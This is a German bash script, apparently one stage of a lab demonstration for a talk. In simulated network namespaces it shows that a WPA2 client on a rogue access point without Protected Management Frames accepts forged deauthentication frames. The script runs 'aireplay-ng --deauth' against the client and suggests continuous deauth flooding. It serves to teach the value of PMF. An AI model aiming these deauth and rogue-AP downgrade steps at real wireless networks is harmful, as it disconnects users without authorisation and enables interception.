#!/usr/bin/env bash
# STAGE 4b — Gegenprobe zu Akt 3: Deauth gegen den WPA2-Client (OHNE PMF)
#
# Zeigt die FEHLENDE HAELFTE des PMF-Kontrasts:
#   - Stage 5 zeigt: Deauth gegen SAE+PMF-Client  -> prallt ab (PMF schuetzt).
#   - Diese Stage zeigt: derselbe Deauth gegen WPA2-Client OHNE PMF -> wird
#     AKZEPTIERT, der Client fliegt raus (wpa_state != COMPLETED).
#
# Voraussetzung: der Client haengt bereits per WPA2 am Rogue-AP (Kanal 6),
# d.h. STAGE 4 (Downgrade) wurde vorher erfolgreich ausgefuehrt.
#
# Kernaussage fuer den Vortrag:
#   PMF ist der Waechter gegen gefaelschte Deauths. Im Transition Mode schlaeft
#   er auf der WPA2-Seite (Rogue: ieee80211w=0) -> genau dort trifft der Angriff.
set -euo pipefail
source "$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)/lib.sh"
need_root

banner "STAGE 4b — Gegenprobe: Deauth gegen WPA2-Client (ohne PMF) TRIFFT"

TGT_BSSID=$(mac_in_ns "$NS_TGT" "$IF_TGT")
ROGUE_BSSID=$(mac_in_ns "$NS_ROGUE" "$IF_ROGUE")
CLI_MAC=$(mac_in_ns "$NS_CLI" "$IF_CLI")

echo "[*] Rogue-AP (nur WPA2, kein PMF): $ROGUE_BSSID (Kanal $CH_ROGUE)"
echo "[*] Client                       : $CLI_MAC"
echo

# --- Vorbedingung pruefen: Client MUSS am Rogue (WPA2) haengen ---------------
bssid_before=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^bssid=//p')
km_before=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^key_mgmt=//p')
state_before=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^wpa_state=//p')

echo "[*] Client-Zustand VOR dem Deauth:"
client_status
echo

if [[ "${bssid_before,,}" != "${ROGUE_BSSID,,}" || "$state_before" != "COMPLETED" ]]; then
  echo "[!] Der Client haengt NICHT (verbunden) am Rogue-AP."
  echo "    Erwartet: bssid=$ROGUE_BSSID, wpa_state=COMPLETED"
  echo "    Gefunden: bssid=$bssid_before, wpa_state=$state_before"
  echo
  echo "    -> Bitte zuerst 'sudo ./04_downgrade.sh' laufen lassen (Client auf WPA2 bringen),"
  echo "       dann diese Gegenprobe erneut starten."
  exit 1
fi

if [[ "$km_before" != "WPA-PSK" && "$km_before" != "WPA2-PSK" ]]; then
  echo "[!] key_mgmt=$km_before (erwartet WPA-PSK/WPA2-PSK). Der Client scheint nicht per WPA2 verbunden."
  echo "    -> Erst Downgrade (Stage 4) ausfuehren."
  exit 1
fi

echo "[+] Vorbedingung ok: Client ist per WPA2 am Rogue verbunden (key_mgmt=$km_before)."
echo

# --- Kontroll-Check: der Monitor muss auf Kanal 6 (Rogue) stehen ------------
mon_ch=$(ip netns exec "$NS_ATK" iw dev "$IF_MON2" info 2>/dev/null | sed -n 's/.*channel \([0-9]\+\).*/\1/p')
echo "[*] Monitor $IF_MON2 steht auf Kanal: ${mon_ch:-unbekannt} (erwartet $CH_ROGUE)."
if [[ "${mon_ch:-}" != "$CH_ROGUE" ]]; then
  echo "[!] $IF_MON2 ist nicht auf Kanal $CH_ROGUE. Setze Kanal ..."
  ip netns exec "$NS_ATK" iw dev "$IF_MON2" set channel "$CH_ROGUE" 2>/dev/null || true
fi
echo

# --- Der eigentliche Angriff: gefaelschte Deauths ueber Kanal 6 (wmon2) ------
# WICHTIG: ueber IF_MON2 (Kanal 6, wo der Rogue sitzt), NICHT IF_MON1 (Kanal 1).
# Der Rogue laeuft mit ieee80211w=0 -> die Deauths sind NICHT geschuetzt und
# werden vom Client akzeptiert.
echo "[*] Feuere dieselben gefaelschten Deauth-Frames wie in Akt 2 --"
echo "    diesmal aber gegen die WPA2-Verbindung am Rogue (Kanal $CH_ROGUE) ..."
ip netns exec "$NS_ATK" aireplay-ng --deauth 10 \
    -a "$ROGUE_BSSID" -c "$CLI_MAC" \
    -D --ignore-negative-one "$IF_MON2" || true

sleep 3

# --- Zustand nachher: hat der Deauth getroffen? -----------------------------
echo
echo "[+] Client-Zustand NACH dem Deauth:"
client_status
echo
bssid_after=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^bssid=//p')
state_after=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^wpa_state=//p')

echo "-----------------------------------------------------------------------------------"
if [[ "$state_after" != "COMPLETED" ]]; then
  echo "[+] DEAUTH HAT GETROFFEN: wpa_state=$state_after (vorher COMPLETED)."
  echo "    Der ungeschuetzte Deauth wurde AKZEPTIERT -> der Client wurde getrennt."
  echo "    => Gegenbeweis zu Akt 3: OHNE PMF (WPA2-Seite) wirkt der Angriff."
elif [[ "${bssid_after,,}" != "${bssid_before,,}" ]]; then
  echo "[+] DEAUTH HAT GEWIRKT: Der Client hat das BSSID gewechselt"
  echo "    (vorher $bssid_before -> jetzt $bssid_after)."
  echo "    Der ungeschuetzte Deauth hat eine Neu-Assoziation ausgeloest."
  echo "    => Gegenbeweis zu Akt 3: OHNE PMF wirkt der Angriff."
else
  echo "[i] Client noch/wieder COMPLETED am selben BSSID ($bssid_after)."
  echo "    Hinweis: wpa_supplicant reassoziiert nach einem akzeptierten Deauth oft"
  echo "    SEHR schnell wieder (dieselbe SSID ist ja weiter da). Der Treffer ist dann"
  echo "    nur kurz sichtbar. Fuer den Beweis in Wireshark zaehlt, dass die Deauth-"
  echo "    Frames auf Kanal $CH_ROGUE liegen UND der Client daraufhin einen NEUEN"
  echo "    4-Way-Handshake faehrt (im Gegensatz zur SAE-Seite, wo nichts passiert)."
  echo
  echo "    Tipp: mehr Deauths (z.B. --deauth 0 fuer Dauerfeuer, mit Strg-C stoppen)"
  echo "    zeigen die Trennung deutlicher; fuer die reine pcap-Auswertung reicht dies."
fi
echo "-----------------------------------------------------------------------------------"
echo

echo "[i] Fuer den Vortrag der Dreiklang (alle drei Frames aus den pcaps):"
echo "    1) Deauth gegen SAE (Kanal $CH_TARGET) -> Client bleibt COMPLETED (PMF schuetzt)."
echo "    2) Downgrade -> WPA2-Assoziation am Rogue (Kanal $CH_ROGUE)."
echo "    3) Deauth gegen WPA2 (Kanal $CH_ROGUE) -> Client wird getrennt (kein PMF)."
echo
echo "    Auswertung der Deauths auf Kanal $CH_ROGUE:"
echo "      tshark -r $CAP_CH6 -Y \"wlan.fc.type_subtype==0x0c\" | wc -l"
echo
echo "    Danach ggf. Baseline wiederherstellen fuer Stage 5:"
echo "      sudo ./03_baseline_sae.sh"
echo "    Weiter mit: sudo ./05_pmf_contrast.sh"
